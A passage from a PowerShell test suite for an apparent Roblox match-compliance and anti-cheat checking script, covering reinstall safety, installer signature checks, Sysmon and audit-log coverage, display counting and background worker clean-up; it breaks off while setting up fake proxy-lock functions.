    # the download-and-start step is a stand-in too: the tests must never fetch or start the real Roblox installer
    Set-Item function:script:Start-AutoRobloxInstall { $global:AutoInstallCalls++; $true }; $global:AutoInstallCalls = 0
}
# The shipped functions are put back after each of these tests. (The earlier 'Remove-Item function:script:X' removed nothing on
# Windows, so the stand-ins stayed and the 'waiting needs 3 ready checks' test below ran against a stand-in instead of the real function.)
$staffStubbed = @('Confirm-TypedAction', 'Remove-FolderSafely', 'Wait-RobloxInstalled', 'Test-DownloadedRobloxInstaller', 'Get-ReinstallExplanation', 'Request-SystemChange', 'Start-AutoRobloxInstall')
$orig = @{}; foreach ($f in $staffStubbed) { $i = Get-Item "function:$f" -ErrorAction SilentlyContinue; if ($i) { $orig[$f] = $i.ScriptBlock } }
function Remove-StaffStubs { foreach ($f in @($orig.Keys)) { Set-Item "function:script:$f" $orig[$f] } }
T executed reinstall 'automatic (stubbed): success when the install finishes and verification passes' { Use-StaffStubs $true; [void](Use-ReinstallSandbox); try { (Invoke-RobloxReinstall) -eq $true } finally { Remove-StaffStubs } }
T executed reinstall 'automatic (stubbed): an install that never finishes is NOT success, and STOP ends the run' { Use-StaffStubs $false; [void](Use-ReinstallSandbox); $global:Answers.Enqueue('STOP'); try { (Invoke-RobloxReinstall) -eq $false } finally { Remove-StaffStubs } }
T executed reinstall 'automatic (stubbed): a check that throws after install returns failure' {
    Use-StaffStubs $true; [void](Use-ReinstallSandbox); $global:C = 0; function Invoke-InstallCheck { $global:C++; if ($global:C -gt 1) { throw 'x' }; New-Assessment }
    $global:Answers.Enqueue('STOP'); try { (Invoke-RobloxReinstall) -eq $false } finally { Remove-StaffStubs } }
T executed reinstall 'automatic (stubbed): a second try can succeed after a first install that never finished' {
    Use-StaffStubs $false; [void](Use-ReinstallSandbox); $global:Tries = 0; function Wait-RobloxInstalled { $global:Tries++; ($global:Tries -ge 2) }; $global:Answers.Enqueue('')
    try { (Invoke-RobloxReinstall) -eq $true } finally { Remove-StaffStubs } }
T executed reinstall 'Tier 2 and 3 reinstall without another question; Tier 1 still asks, and a no deletes nothing' {
    Use-StaffStubs $true; [void](Use-ReinstallSandbox); $global:Del = 0; $global:Asked = 0; $was = $global:FullChecks
    function Remove-FolderSafely { $global:Del++; [PSCustomObject]@{ Ok = $true; Why = '' } }; function Confirm-TypedAction { $global:Asked++; $false }
    try { $global:FullChecks = $true; $a = Invoke-RobloxReinstall; $x = "$a $($global:Asked) $($global:Del -gt 0)"; $global:Del = 0; $global:FullChecks = $false; $b = Invoke-RobloxReinstall; $y = "$b $($global:Asked) $($global:Del)" } finally { $global:FullChecks = $was; Remove-StaffStubs }
    if ($x -eq 'True 0 True' -and $y -eq 'False 1 0') { $true } else { "$x / $y" } }
T executed reinstall 'the old FPS limit is read from the Roblox settings file' {
    $f = Join-Path $sandbox 'gbs.xml'; Set-Content $f '<roblox><int name="FramerateCap">360</int></roblox>'; (Get-RobloxFpsCapFromFile $f) -eq 360 -and $null -eq (Get-RobloxFpsCapFromFile (Join-Path $sandbox 'nope.xml')) }
T executed reinstall 'install is ready only when the game program exists' {
    $r = Join-Path $sandbox 'rbxready'; New-Item -ItemType Directory (Join-Path $r 'Versions/version-a') -Force | Out-Null
    $empty = -not (Test-RobloxInstallReady -Root $r); Set-Content (Join-Path $r 'Versions/version-a/RobloxPlayerBeta.exe') 'x'; $empty -and (Test-RobloxInstallReady -Root $r) }
T executed reinstall 'waiting needs 3 ready checks in a row' {
    $global:N = 0; $seq = @($false, $true, $true, $false, $true, $true, $true)
    $ok = Wait-RobloxInstalled -TimeoutSeconds 60 -Ready { $v = $seq[[Math]::Min($global:N, $seq.Count - 1)]; $global:N++; $v } -Pause { param($s) }
    $ok -and $global:N -eq 7 }
T executed reinstall 'waiting gives up at the time limit' { -not (Wait-RobloxInstalled -TimeoutSeconds 9 -Ready { $false } -Pause { param($s) } -Running { $true }) -and $global:RobloxWaitWhy -eq 'time' }
T executed installer 'an install for the whole PC (Program Files) is found too: this is why the wait never ended' {
    [void](Use-ReinstallSandbox @() @()); $d = Join-Path ${env:ProgramFiles(x86)} 'Roblox/Versions/version-x'; $none = -not (Test-RobloxInstallReady)
    New-Item -ItemType Directory $d -Force | Out-Null; Set-Content (Join-Path $d 'RobloxPlayerBeta.exe') 'x'; $none -and (Test-RobloxInstallReady) -and @(Get-RobloxInstallFolders).Count -eq 2 }
T executed installer 'an install from before this attempt does not count as finished' {
    $v = Use-ReinstallSandbox @() @('version-a'); Set-Content (Join-Path $v 'version-a/RobloxPlayerBeta.exe') 'x'
    (Test-RobloxInstallReady -Since (Get-Date).AddMinutes(-5)) -and -not (Test-RobloxInstallReady -Since (Get-Date).AddMinutes(5)) }
T executed installer 'an installer that stays open does not block for ever, whatever its file is called' {
    $v = Use-ReinstallSandbox @() @('version-a'); Set-Content (Join-Path $v 'version-a/RobloxPlayerBeta.exe') 'x'; Set-Content (Join-Path $v 'version-a/AppSettings.xml') 'x'
    function Get-Process { param($Name) if ('RobloxPlayerInstaller (1)' -like $Name) { 1 } }
    $global:InstallWatch = @{ Key = ''; At = [datetime]::MinValue }; $first = Test-RobloxInstallReady; $second = Test-RobloxInstallReady
    $global:InstallWatch.At = (Get-Date).AddSeconds(-60); -not $first -and -not $second -and (Test-RobloxInstallReady) }
T executed installer 'the wait ends early when the installer closed without installing anything' {
    $global:N = 0; $ok = Wait-RobloxInstalled -TimeoutSeconds 1200 -Ready { $false } -Running { $global:N++; $global:N -le 3 } -Pause { param($s) } -GoneSeconds 30
    -not $ok -and $global:RobloxWaitWhy -eq 'closed' -and $global:N -lt 20 }
T executed installer 'the wait does not end early while the player has not opened the browser download yet' {
    $global:N = 0; $ok = Wait-RobloxInstalled -TimeoutSeconds 300 -Ready { $global:N++; $global:N -gt 60 } -Running { $false } -Pause { param($s) } -GoneSeconds 30; $ok }
T executed installer 'the time limit is real time, not only the pauses between checks' {
    $w = [Diagnostics.Stopwatch]::StartNew(); [void](Wait-RobloxInstalled -TimeoutSeconds 3 -StepSeconds 1 -Ready { [Threading.Thread]::Sleep(1500); $false } -Running { $true } -Pause { param($s) }); $w.Elapsed.TotalSeconds -lt 5.5 }
T executed installer 'as administrator the installer is opened through the desktop (normal rights) first' {
    function Test-RunningAsAdmin { $true }; $global:Direct = 0; function Start-Process { $global:Direct++ }; function Invoke-DesktopOpen { $true }; function Get-Process { 1 }
    (Start-AsPlayer -Target 'C:\t\RobloxPlayerInstaller.exe' -Expect 'RobloxPlayerInstaller*') -eq 'normal rights' -and $global:Direct -eq 0 }
T executed installer 'when the desktop cannot open it, it still starts, and the log says it had administrator rights' {
    function Test-RunningAsAdmin { $true }; $global:Last = ''; function Start-Process { param($FilePath, $ArgumentList, $ErrorAction) $global:Last = $FilePath }; function Invoke-DesktopOpen { $false }
    function Get-Process { if ($global:Last -like '*RobloxPlayerInstaller.exe') { 1 } }
    (Start-AsPlayer -Target 'C:\t\RobloxPlayerInstaller.exe' -Expect 'RobloxPlayerInstaller*' -WaitSeconds 1) -eq 'administrator rights' }
T executed installer 'a program that never starts is reported as not started' {
    function Test-RunningAsAdmin { $true }; function Start-Process {}; function Invoke-DesktopOpen { $true }; function Get-Process {}; (Start-AsPlayer -Target 'C:\t\x.exe' -Expect 'x*' -WaitSeconds 1) -eq '' }
T executed installer 'a download that is not signed by Roblox is never started; the second address is tried' {
    $global:Started = @(); $global:Urls = @(); $env:TEMP = $sandbox
    function Get-OfficialRobloxInstaller { param($Url, $DestinationFolder) $global:Urls += $Url; [PSCustomObject]@{ Ok = $true; Path = "$Url"; FinalUrl = $Url; Why = '' } }
    function Test-RobloxInstaller { param($Path, $KnownHashes) [PSCustomObject]@{ Ok = ($Path -like '*rbxcdn*'); Why = 'w'; Sha256 = 'h'; Status = 's'; Signer = 'x' } }
    function Start-AsPlayer { param($Target, $Expect) $global:Started += $Target; 'normal rights' }
    try { $r = Start-AutoRobloxInstall } finally { $env:TEMP = $savedTemp }
    $r -and $global:Urls.Count -eq 2 -and $global:Started.Count -eq 1 -and $global:Started[0] -like '*rbxcdn*' -and @($global:Findings).Count -eq 1 }
T executed installer 'a failed first try leaves no install flags behind when a later try passes' {
    Use-StaffStubs $true; [void](Use-ReinstallSandbox); $global:Reg = 0; $global:Look = 0
    function Invoke-InstallCheck { param($Phase, $Assessment, [switch]$AssessOnly) if ($AssessOnly) { $global:Look++; if ($global:Look -eq 1) { return (New-Assessment 'half written') } } else { $global:Reg++ }; New-Assessment }
    $global:Answers.Enqueue(''); try { $ok = Invoke-RobloxReinstall } finally { Remove-StaffStubs }; $ok -and $global:Look -eq 2 -and $global:Reg -eq 2 }
T executed installer 'slow internet: while the installer still works, Enter keeps waiting and nothing is deleted' {
    Use-StaffStubs $false; [void](Use-ReinstallSandbox); $global:W = 0; $global:Del = 0
    function Wait-RobloxInstalled { $global:W++; ($global:W -ge 3) }; function Get-RobloxInstallerProcess { if ($global:W -lt 3) { 1 } }; function Remove-FolderSafely { $global:Del++; [PSCustomObject]@{ Ok = $true; Why = '' } }
    $global:Answers.Enqueue(''); $global:Answers.Enqueue(''); try { $ok = Invoke-RobloxReinstall } finally { Remove-StaffStubs }; $ok -and $global:W -eq 3 -and $global:Del -eq 1 }
T executed installer 'an unclear answer after a failed try asks again instead of deleting' {
    Use-StaffStubs $false; [void](Use-ReinstallSandbox); $global:Del = 0; function Remove-FolderSafely { $global:Del++; [PSCustomObject]@{ Ok = $true; Why = '' } }
    foreach ($x in 'no', 'what', 'STOP') { $global:Answers.Enqueue($x) }; try { $ok = Invoke-RobloxReinstall } finally { Remove-StaffStubs }; -not $ok -and $global:Del -eq 1 -and $global:Answers.Count -eq 0 }
function New-InstallFacts($files, $studio = @()) { [PSCustomObject]@{ Taken = (Get-Date); Roots = @('C:\r\Versions'); Launchers = @(); Protocol = $null; RobloxProcesses = @(); FilesCapped = $false; ClientSettings = @(); Errors = @(); StudioDirs = @($studio)
    VersionDirs = @([PSCustomObject]@{ HasPlayer = $true }); Files = @($files | ForEach-Object { [PSCustomObject]@{ Path = "C:\r\Versions\v\$_"; SigStatus = 'NotSigned'; SigCn = ''; Size = 1; Modified = (Get-Date) } }) } }
T executed installer 'Roblox''s own unsigned installer copy is a note, not a problem' { $v = Get-RobloxInstallVerdict (New-InstallFacts 'RobloxPlayerInstaller.exe'); $v.Status -eq 'Supported' -and @($v.Findings).Count -eq 0 -and @($v.Notes).Count -eq 1 }
T executed installer 'any other unsigned file next to the game is still reported' { $ok = $true; foreach ($n in 'evil.dll', 'RobloxPlayerInstaller.dll', 'xRobloxPlayerInstaller.exe') { if (@((Get-RobloxInstallVerdict (New-InstallFacts $n)).Findings | Where-Object Kind -eq 'UnexpectedFile').Count -ne 1) { $ok = $false } }; $ok }
T executed installer 'only a real Studio folder is skipped: the game or a fake Studio program in it brings it back' {
    $d = Join-Path $sandbox 'studio1'; New-Item -ItemType Directory $d -Force | Out-Null; Set-Content (Join-Path $d 'RobloxStudioBeta.exe') 'x'
    function Get-SigInfo { [PSCustomObject]@{ Status = $global:Sg; Cn = 'Roblox Corporation' } }
    $global:Sg = 'Valid'; $a = Test-RobloxStudioFolder $d; $global:Sg = 'NotSigned'; $b = Test-RobloxStudioFolder $d; $global:Sg = 'Valid'; Set-Content (Join-Path $d 'RobloxPlayerBeta.exe') 'x'; $a -and -not $b -and -not (Test-RobloxStudioFolder $d) }
T executed installer 'a check that found no game does not read as completed' { [void](& $origInstallCheck 'end of match' -Assessment ([PSCustomObject]@{ Status = 'NotInstalled'; Findings = @(); Notes = @(); Facts = [PSCustomObject]@{ VersionDirs = @(); Errors = @(); FilesCapped = $false } })); (Outcome) -eq 'INCOMPLETE' }
T executed installer 'a main folder of the PC is never deleted, even if it is the expected one' {
    [void](Use-ReinstallSandbox); New-Item -ItemType Directory $env:ProgramFiles -Force | Out-Null
    $r = @($env:LOCALAPPDATA, $env:ProgramFiles | ForEach-Object { Remove-FolderSafely -Path $_ -ExpectedPath $_ }); @($r | Where-Object Ok).Count -eq 0 -and (Test-Path $env:LOCALAPPDATA) -and (Test-Path $env:ProgramFiles) }
T executed installer 'the old FPS limit is written back and read back' { $f = Join-Path $sandbox 'gbs2.xml'; Set-Content $f '<roblox><int name="FramerateCap">-1</int></roblox>'; (Set-RobloxFpsCap $f 144) -and (Get-RobloxFpsCapFromFile $f) -eq 144 }
T executed installer 'a window of another Windows account is noticed; an unknown owner is not an accusation' { (Test-WrongAccount ([PSCustomObject]@{ Sid = 'S-1-5-21-1' }) 'S-1-5-21-2') -and -not (Test-WrongAccount ([PSCustomObject]@{ Sid = 'S-1-5-21-2' }) 'S-1-5-21-2') -and -not (Test-WrongAccount $null 'S-1-5-21-2') }
$env:ProgramFiles = $savedPf; ${env:ProgramFiles(x86)} = $savedPf86
Set-Item function:script:Invoke-InstallCheck $origInstallCheck; Set-Item function:script:Show-InstallVerification $origShow; Set-Item function:script:Register-InstallVerification $origReg
foreach ($f in $orig.Keys) { Set-Item "function:script:$f" $orig[$f] }

# ===================== Malwarebytes removed =====================
T executed removal 'tiers 2 and 3 run the before-launch steps without any Malwarebytes step' {
    $all = $true
    foreach ($t in '2', '3') {
        $script:tier = $t; $global:Called = @()
        foreach ($f in $funcAsts | Where-Object { $_.Name -like 'Step-*' }) { Set-Item "function:local:$($f.Name)" ([scriptblock]::Create("`$global:Called += '$($f.Name)'")) }
        Invoke-BeforeLaunching
        if (@($global:Called | Where-Object { $_ -match '(?i)malware' }).Count -or $global:Called -notcontains 'Step-UAC') { $all = $false }
    }
    $all }
T executed removal 'a clean Tier 2 state is Compliant with no antivirus scan requirement' { $global:FullChecks = $true; (Outcome) -eq 'CLEAN' }
T static removal 'no Malwarebytes function is defined or called' {
    $cmds = @(@($ast, $libTree) | ForEach-Object { $_.FindAll({ $args[0] -is [System.Management.Automation.Language.CommandAst] }, $true) } | ForEach-Object { $_.GetCommandName() })
    @(@($funcAsts.Name) + $cmds | Where-Object { $_ -match '(?i)malware|mbam' }).Count -eq 0 }
T static removal 'no Malwarebytes download, results folder, prompt or variable remains' {
    $source -notmatch '(?i)mbamupdates|MBSetup|MBAMService\\ScanResults|\$(global:)?Malwarebytes|FScanMalwarebytes|Dashboard > Scanner' }
T static removal 'the background step list only names functions that exist' {
    $defined = @($libTree.FindAll({ $args[0] -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true) | ForEach-Object { $_.Name })
    $listed = @([regex]::Matches((($libTree.EndBlock.Statements | Where-Object { $_.Name -eq 'FRun' }).Extent.Text), "'(FScan\w+)'") | ForEach-Object { $_.Groups[1].Value })
    $listed.Count -gt 5 -and @($listed | Where-Object { $defined -notcontains $_ }).Count -eq 0 }
T static removal 'an installed Malwarebytes is still recognised as security software, so it is not treated as an unallowed program' {
    $source -match "Class = 'Malwarebytes'; Spare = \`$true" -and $source -match "\`$allowedClasses = @\([^)]*'Malwarebytes'" }

# ===================== static =====================
T static parse 'the script parses with no errors' { @($perr).Count -eq 0 }
T static parse 'the embedded background library parses with no errors' { @($libParseErrors).Count -eq 0 }
T static safety 'system changes are on, as the owner chose' { $source -match '(?m)^\$global:AllowSystemChanges\s*=\s*\$true' }
T static safety 'the manual reinstall route has no delete, stop-process or program start' {
    $f = ($funcAsts | Where-Object Name -eq 'Invoke-RobloxManualReinstall').Extent.Text; $f -notmatch '(?i)\b(Remove-Item|Remove-FolderSafely|Stop-Process|Start-Process)\b' }
T static compat 'no Get-ChildItem combines -LiteralPath with -Include' {
    @(@($source, $libText) | ForEach-Object { [regex]::Matches($_, '(?i)Get-ChildItem[^|\r\n]*-LiteralPath[^|\r\n]*-Include') }).Count -eq 0 }
T static compat 'script is plain ASCII' { [System.Text.Encoding]::GetEncoding(28591).GetString([System.IO.File]::ReadAllBytes($Script)) -notmatch '[^\x00-\x7F]' }
T static wiring 'the end-of-match wait is extended when checks were held' { $source -match 'Merge-ForensicResults -Wait -TimeoutSec \$bgWait' }
T static wiring 'the outcome file is refreshed before the manifest is written' { $s = ($funcAsts | Where-Object Name -eq 'Save-FinalPackage').Extent.Text; $s.IndexOf('Update-FinalOutcomeFiles') -gt 0 -and $s.IndexOf('Update-FinalOutcomeFiles') -lt $s.IndexOf('Write-Manifest') }

# ===================== second round: remaining issues =====================
T executed round2 'an allowed-list hit is unresolved for staff, not confirmed and not Compliant' { Add-Finding 'RULE' 'AllowedPrograms' 'a program outside the list' 'd'; (Outcome) -eq 'SUSPICIOUS' }
T executed round2 'a display rule break next to an allowed-list hit is still confirmed' { Add-Finding 'RULE' 'AllowedPrograms' 'p' 'd'; Add-Finding 'RULE' 'Display' 'two displays' 'd2'; $r = Get-CurrentFinalOutcome; $r.Outcome -eq 'RULE BROKEN' -and $r.Confirmed.Count -eq 1 }
T executed round2 'Sysmon not installed does not block Compliant and is listed' {
    $global:EvidenceData = @{}; function Get-WinEvent { throw 'There is not an event log on the localhost computer that matches "Microsoft-Windows-Sysmon/Operational".' }
    Get-AccessEvents; (Outcome) -eq 'CLEAN' -and ((@(Get-FinalOutcomeLines) -join ' ') -match 'Not on this PC.*Sysmon') }
T executed round2 'a Sysmon log that cannot be opened still blocks Compliant' {
    $global:EvidenceData = @{}; function Get-WinEvent { throw 'Access is denied.' }
    Get-AccessEvents; (Outcome) -eq 'INCOMPLETE' }
T executed round2 'any other Sysmon read error still blocks Compliant' {
    $global:EvidenceData = @{}; function Get-WinEvent { throw 'The RPC server is unavailable.' }
    Get-AccessEvents; (Outcome) -eq 'INCOMPLETE' }
T executed round2 'no read/write record file does not block Compliant' {
    $global:EvidenceData = @{}; $global:RwCollectorName = 'Process memory read/write observations (operation-level records)'
    [void](Get-ReadWriteObservations @((Join-Path $sandbox 'none.json'))); (Outcome) -eq 'CLEAN' }
function Invoke-ExitRead($stat) {
    $global:ProcRegistry = @{}; $global:GuardLog = @(); $global:LogStatus = @{ 'Security|4689' = $stat }
    function Get-Parsed { @() }; try { Complete-ProcessRelationships | Out-Null } catch {}
    @($global:Health | Where-Object Name -eq 'Process exit events (Security 4689)').Count
}
T executed round2 'exit auditing off (log read, nothing in it) does not block Compliant' { (Invoke-ExitRead 'readable, no matching events in the last 2 day(s)') -eq 1 -and (Outcome) -eq 'CLEAN' }
T executed round2 'exit records that cannot be read still block Compliant' { (Invoke-ExitRead 'could not be read: access denied') -eq 1 -and (Outcome) -eq 'INCOMPLETE' }
T executed round2 'the optional mark never excuses a Failed row' { Set-Collector 'Process-access events (Sysmon event 10, optional)' 'Failed' 'x'; Set-OptionalAbsent 'Process-access events (Sysmon event 10, optional)'; (Outcome) -eq 'INCOMPLETE' }
T executed round2 'a later result for the same source drops the optional mark' { $n = 'Process-access events (Sysmon event 10, optional)'; Set-Collector $n 'Unavailable' 'x'; Set-OptionalAbsent $n; Set-Collector $n 'Unavailable' 'access denied'; (Outcome) -eq 'INCOMPLETE' }
T executed round2 'a check cut off by its time limit cannot end Compliant' {
    $global:BgJobs = @(New-FakeJob @([PSCustomObject]@{ Kind = 'COVER'; Title = 'time limit reached: Browser-history sweep stopped after 120 seconds.' })); Merge-ForensicResults; (Outcome) -eq 'INCOMPLETE' }
T executed round2 'a check between files holds while Roblox is open and counts the held time' {
    $global:FHoldForRoblox = $true; $global:FYieldChecked = $null; $global:FHeldSeconds = 0.0; $global:FCtx = @{ Sync = (New-Sync) }; $global:Polls = 0
    function FRobloxIsOpen { $global:Polls++; return ($global:Polls -lt 4) }; function FNote {}; function Start-Sleep { [System.Threading.Thread]::Sleep(30) }
    FYieldToRoblox; $r = $global:Polls -eq 4 -and $global:FHeldSeconds -gt 0; $global:FHoldForRoblox = $false; $r }
T executed round2 'the live sampler is never held between files' { $global:FHoldForRoblox = $false; $global:Polls = 0; function FRobloxIsOpen { $global:Polls++; $true }; FYieldToRoblox; $global:Polls -eq 0 }
T executed round2 'held time does not use up a time limit' { $global:FHeldSeconds = 500.0; (FBudgetUsed ((Get-Date).AddSeconds(-510)) 0.0) -lt 15 }
function Invoke-FakeRun([bool]$robloxAtStart, $matchStart, [bool]$stop = $false) {
    $global:FCtx = @{ Sync = [hashtable]::Synchronized(@{ Stop = $stop; Hard = $false; MatchStart = $matchStart }); ExtraVuln = @() }
    $global:Added = New-Object System.Collections.ArrayList; $global:Open = $robloxAtStart
    function FAdd($k, $a, $t) { [void]$global:Added.Add([string]$t) }; function FNote {}
    function FRobloxIsOpen { $global:Open }; function Start-Sleep { [System.Threading.Thread]::Sleep(20); $global:Open = $false }
    foreach ($n in 'FScanPosture', 'FScanDefender', 'FScanExecHistory', 'FScanKnownHashes', 'FScanDrivers', 'FScanPersistence', 'FScanCerts', 'FScanDma', 'FScanProcessMemory', 'FScanVisualAssist') { Set-Item "function:local:$n" {} }
    FRun 'artifacts'; $global:FHoldForRoblox = $false
    return @($global:Added)
}
T executed round2 'a process check held into the match is reported as delayed' {
    # held only just before the process-memory step
    $global:FCtx = $null; $global:Calls = 0
    $global:Sync2 = [hashtable]::Synchronized(@{ Stop = $false; Hard = $false; MatchStart = (Get-Date) }); $global:FCtx = @{ Sync = $global:Sync2; ExtraVuln = @() }
    $global:Added = New-Object System.Collections.ArrayList; $global:Open = $false
    function FAdd($k, $a, $t) { [void]$global:Added.Add([string]$t) }; function FNote {}
    function FRobloxIsOpen { $global:Open }; function Start-Sleep { [System.Threading.Thread]::Sleep(20); $global:Open = $false }
    foreach ($n in 'FScanPosture', 'FScanDefender', 'FScanExecHistory', 'FScanKnownHashes', 'FScanDrivers', 'FScanPersistence', 'FScanCerts', 'FScanProcessMemory', 'FScanVisualAssist') { Set-Item "function:local:$n" {} }
    Set-Item function:FScanDma { $global:Open = $true }
    FRun 'artifacts'; $global:FHoldForRoblox = $false
    @($global:Added | Where-Object { $_ -like 'delayed into the match: ScanProcessMemory*' }).Count -eq 1 -and @($global:Added | Where-Object { $_ -like 'delayed*' }).Count -eq 1 }
T executed round2 'a hold that ends before the match starts is not reported as delayed' { @(Invoke-FakeRun $true $null | Where-Object { $_ -like 'delayed*' }).Count -eq 0 }
T executed round2 'nothing is reported delayed once the match has ended, even with Roblox still open' { @(Invoke-FakeRun $true (Get-Date) $true | Where-Object { $_ -like 'delayed*' }).Count -eq 0 }
T executed round2 'a delayed process check cannot end Compliant' {
    $global:BgJobs = @(New-FakeJob @([PSCustomObject]@{ Kind = 'COVER'; Title = 'delayed into the match: ScanProcessMemory waited for Roblox, so a program that closed in the meantime was not examined' })); Merge-ForensicResults; (Outcome) -eq 'INCOMPLETE' }
function New-StuckJob([bool]$done) {
    $j = New-FakeJob @() $done; $global:Disposed = 0
    $j.PS | Add-Member ScriptMethod Dispose { $global:Disposed++ } -Force; $j.RS | Add-Member ScriptMethod Close { $global:Disposed++ } -Force; $j }
T executed round2 'a worker that did not stop is not disposed (dispose would block)' { Stop-BackgroundJob (New-StuckJob $false); $global:Disposed -eq 0 }
T executed round2 'a worker that stopped is disposed' { Stop-BackgroundJob (New-StuckJob $true); $global:Disposed -eq 2 }
T static round2 'no background time limit counts held time or cuts off silently' { $libText -notmatch '\(\(Get-Date\) - \$t\d?\w*\)\.TotalSeconds -gt \d+\) \{ (FNote|break)' }

# ===================== found by the independent review =====================
foreach ($heldAt in 'FScanExecHistory', 'FScanDma') {
    T executed review ("a hold starting before $heldAt still reports the process check as delayed") {
        $global:FCtx = @{ Sync = [hashtable]::Synchronized(@{ Stop = $false; Hard = $false; MatchStart = (Get-Date) }); ExtraVuln = @(); ScanMode = 'Standard' }
        $global:Added = New-Object System.Collections.ArrayList; $global:Open = $false
        function FAdd($k, $a, $t) { [void]$global:Added.Add([string]$t) }; function FNote {}
        function FRobloxIsOpen { $global:Open }; function Start-Sleep { [System.Threading.Thread]::Sleep(20); $global:Open = $false }
        foreach ($n in 'FScanPosture', 'FScanDefender', 'FScanExecHistory', 'FScanKnownHashes', 'FScanDrivers', 'FScanPersistence', 'FScanCerts', 'FScanDma', 'FScanProcessMemory', 'FScanVisualAssist') { Set-Item "function:local:$n" {} }
        Set-Item "function:local:$heldAt" { $global:Open = $true }
        FRun 'artifacts'; $global:FHoldForRoblox = $false
        $d = @($global:Added | Where-Object { $_ -like 'delayed*' })
        $d.Count -eq 1 -and $d[0] -like 'delayed into the match: ScanProcessMemory*' }
}
T executed review 'package clean-up leaves a stuck worker without calling anything that blocks' {
    $j = New-StuckJob $false; $j.PS | Add-Member ScriptMethod Stop { $global:Disposed += 100 } -Force; $global:BgJobs = @($j); $global:GuardPS = $null; $global:GuardRS = $null
    $n = Close-Leftovers; $n -eq 1 -and $global:Disposed -eq 0 -and @($global:BgJobs).Count -eq 0 }
T executed review 'an allowed-list hit reads as staff review in the rule results and classification' {
    $global:RuleChecked = @{}; Add-Finding 'RULE' 'AllowedPrograms' 'p' 'd'; Add-Finding 'RULE' 'Display' 'two' 'd2'
    $rr = @(Get-RuleResults); $f = $global:Findings[0]; $i = Get-FindingInfo $f
    ($rr | Where-Object Id -eq 'AllowedPrograms').Result -eq 'REVIEW' -and ($rr | Where-Object Id -eq 'Display').Result -eq 'FAIL' -and (Get-Classification $f $i) -eq 'Investigative lead' -and $i.Look -match 'Staff decide' }

# ===================== audit round: verified bugs =====================
# earlier sections replace these two with empty stand-ins, so the shipped versions are loaded again
foreach ($f in @($top | Where-Object { $_.Name -in 'Stop-SessionGuard', 'Assert-SingleDisplay' })) { . ([scriptblock]::Create($f.Extent.Text)) }
T executed display 'when nothing can count the displays the answer is 0 (unknown), not 1' {
    $global:NativeOk = $false; function Add-Type {}; function Get-CimInstance { throw 'WMI unavailable' }; function Get-FormsScreens { @() }; (Get-ActiveDisplayCount) -eq 0 }
T executed display 'WMI is not queried when Windows display paths answer' {
    class RecNative { static [object] DisplayPaths() { return @(1, 2) } }
    $global:NativeOk = $true; $global:Wmi = 0; function Get-CimInstance { $global:Wmi++ }
    (Get-ActiveDisplayCount) -eq 2 -and $global:Wmi -eq 0 }
T executed display 'an uncountable display set-up does not print confirmed and cannot end Compliant' {
    function Get-ActiveDisplayCount { 0 }; Assert-SingleDisplay; (Outcome) -eq 'INCOMPLETE' }
T executed display 'one display still passes the set-up check' { function Get-ActiveDisplayCount { 1 }; function Get-PnpDevice { @() }; Assert-SingleDisplay; (Outcome) -eq 'CLEAN' }
T executed display 'a failing display scan is recorded and the scan pass carries on' {
    function Scan-Displays { throw 'boom' }; function Start-ScanMeasurement {}; $global:FullChecks = $false
    try { Invoke-AllScans 'TEST' } catch {}
    @($global:Collectors.Values | Where-Object { $_.Name -like 'Scan-Displays*' -and $_.State -eq 'Failed' }).Count -eq 1 }

function Set-FakeGuard($async) {
    $global:GuardBag = [System.Collections.ArrayList]::Synchronized((New-Object System.Collections.ArrayList))
    $global:GuardCtl = [hashtable]::Synchronized(@{ Stop = $false; ProxyLock = $false; Checks = 100; MaxGapSec = 0; ProxyFix = 0; Errors = 0; Started = (Get-Date); LastBeat = (Get-Date); Gaps = (New-Object System.Collections.ArrayList); HandleRuns = 0; HandleFails = 0; NetFails = 0 })
    $global:GuardAsync = $async; $global:GuardRS = $null; $global:Calls = New-Object System.Collections.ArrayList
    $ps = [PSCustomObject]@{}; foreach ($m in 'Stop', 'Dispose') { $ps | Add-Member ScriptMethod $m ([scriptblock]::Create("[void]`$global:Calls.Add('$m')")) }
    $ps | Add-Member ScriptMethod BeginStop { param($a, $b) [void]$global:Calls.Add('BeginStop') }; $global:GuardPS = $ps
}
T executed guard 'records written while the worker is finishing are included' {
    $global:Polls = 0; $a = [PSCustomObject]@{}; $a | Add-Member ScriptProperty IsCompleted { $global:Polls++; if ($global:Polls -eq 5) { [void]$global:GuardBag.Add([PSCustomObject]@{ Kind = 'LAST' }) }; $global:Polls -ge 5 }
    Set-FakeGuard $a; $global:Polls = 0; $a2 = $a
    # first look is the died-early check, so it must still read as running
    Stop-SessionGuard; @($global:GuardLog | Where-Object Kind -eq 'LAST').Count -eq 1 -and -not $global:Collectors.Contains('Session monitoring') }
T executed guard 'a worker that never finishes is reported, not waited on or disposed' {
    # the clock in this test moves on half a second at every look, so the thirty-second limit is reached without sitting it out
    Set-FakeGuard ([PSCustomObject]@{ IsCompleted = $false }); $global:Tick = 0; function Start-Sleep { [System.Threading.Thread]::Sleep(1) }; function Get-Date { $global:Tick++; [datetime]::Now.AddMilliseconds(500 * $global:Tick) }
    Stop-SessionGuard; $global:Collectors['Session monitoring'].State -eq 'Failed' -and ($global:Calls -join ',') -eq 'BeginStop' -and (Outcome) -eq 'INCOMPLETE' }
T executed guard 'a guard that had already died cannot end Compliant' { Set-FakeGuard ([PSCustomObject]@{ IsCompleted = $true }); Stop-SessionGuard; (Outcome) -eq 'INCOMPLETE' }

$lockBytes = [System.Text.Encoding]::ASCII.GetBytes('xx127.0.0.1:1')
function Set-FakeProxy($start, [int]$netshExit = 0, [bool]$readable = $true) {
    $global:Reg = $start; $global:NetshExit = $netshExit; $global:Readable = $readable; $global:Netsh = New-Object System.Collections.ArrayList; $global:LockSeen = $null
    $global:ProxyBaseline = $null; $global:ProxyChangedByUs = $false; $global:AllowSystemChanges = $true; $global:Blocked = New-Object System.Collections.ArrayList
    $global:GuardCtl = [hashtable]::Synchronized(@{ ProxyLock = $false }); $global:ProxyRegKey = 'HKLM:\fake'
}
function Get-ItemProperty { if (-not $global:Readable) { throw 'access denied' }; [PSCustomObject]@{ WinHttpSettings = $global:Reg } }
function Set-ItemProperty { param($LiteralPath, $Name, $Value, $Type, $ErrorAction) $global:Reg = $Value }
function netsh { [void]$global:Netsh.Add(($args -join ' ')); if ($global:GuardCtl) { $global:LockSeen = $global:GuardCtl.ProxyLock }; $global:LASTEXITCODE = $global:NetshExit
